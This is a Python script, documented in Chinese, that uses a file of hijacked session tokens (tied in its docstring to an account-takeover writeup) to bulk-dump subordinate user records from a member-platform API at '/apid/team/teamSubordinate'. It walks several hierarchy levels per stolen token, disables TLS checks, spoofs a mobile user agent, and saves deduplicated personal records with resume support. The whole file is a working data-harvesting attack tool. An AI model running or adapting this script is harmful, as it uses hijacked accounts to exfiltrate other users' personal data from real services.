#!/usr/bin/env python3
"""会员盘上下级批量 dump —— 对全部在控 token 拉 level=1..N 子树，按 id 去重落 jsonl。

配套 references/member-hierarchy-ascent-ato.md。

用法:
  python3 member_hierarchy_ascent.py \\
    --base https://target \\
    --tokens hits.jsonl \\
    --sub /apid/team/teamSubordinate \\
    --out tree.jsonl

tokens.jsonl 每行需含: id, token（可选 realName / parentPath）。
同一 id 多条记录时 last-write-wins（取最后一条 = 最近登录的 token）。
断点续传：--out 已存在时先读入已知 id，跳过重复。
"""
import argparse
import json
import os
import time

import requests

requests.packages.urllib3.disable_warnings()

UA = ("Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) "
      "AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148")


def load_tokens(path):
    """last-write-wins：同一 id 的多条记录只剩最后一条。"""
    seen = {}
    with open(path, encoding="utf-8") as f:
        for line in f:
            line = line.strip()
            if not line:
                continue
            try:
                d = json.loads(line)
            except Exception:
                continue
            tk = d.get("token") or d.get("tok") or d.get("Authorization")
            if not tk:
                continue
            seen[str(d.get("id"))] = {
                "id": d.get("id"),
                "token": tk,
                "name": d.get("realName") or d.get("name"),
                "parentPath": d.get("parentPath"),
            }
    return list(seen.values())


def dump_one(sess, base, sub, header, tok, levels, page_size):
    rows = []
    for lv in range(1, levels + 1):
        try:
            r = sess.get(
                base + sub,
                params={"level": lv, "pageNum": 1, "pageSize": page_size},
                headers={header: tok, "User-Agent": UA, "Accept": "application/json"},
                timeout=40,
                verify=False,
            )
            j = r.json()
        except Exception:
            break
        data = j.get("data") or {}
        if not isinstance(data, dict):
            break
        rs = data.get("rows") or data.get("list") or []
        if not rs:
            break
        rows.extend(rs)
        if len(rs) < page_size:
            break
    return rows


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True, help="https://target")
    ap.add_argument("--tokens", required=True, help="jsonl: {id, token}")
    ap.add_argument("--sub", default="/apid/team/teamSubordinate")
    ap.add_argument("--out", default="tree.jsonl")
    ap.add_argument("--levels", type=int, default=3)
    ap.add_argument("--page-size", type=int, default=2000)
    ap.add_argument("--header", default="token", help="token 请求头名")
    ap.add_argument("--gap", type=float, default=1.0, help="每账号间隔秒")
    a = ap.parse_args()

    toks = load_tokens(a.tokens)
    print(f"[*] tokens={len(toks)}")

    seen = set()
    if os.path.exists(a.out):
        with open(a.out, encoding="utf-8") as f:
            for line in f:
                try:
                    seen.add(str(json.loads(line).get("id")))
                except Exception:
                    pass
    print(f"[*] resume: {len(seen)} known ids")

    sess = requests.Session()
    new = 0
    with open(a.out, "a", encoding="utf-8") as f:
        for i, t in enumerate(toks, 1):
            try:
                rows = dump_one(sess, a.base, a.sub, a.header, t["token"],
                                a.levels, a.page_size)
            except Exception as e:
                print(f"[{i}/{len(toks)}] {t['id']} ERR {e}", flush=True)
                time.sleep(a.gap * 3)
                continue
            n = 0
            for r in rows:
                rid = str(r.get("id"))
                if rid in seen:
                    continue
                seen.add(rid)
                r["_root"] = t["id"]
                r["_rootName"] = t.get("name")
                f.write(json.dumps(r, ensure_ascii=False) + "\n")
                n += 1
            f.flush()
            new += n
            print(f"[{i}/{len(toks)}] {t['id']} +{n} total_new={new}", flush=True)
            time.sleep(a.gap)

    print(f"[=] new={new}")


if __name__ == "__main__":
    main()
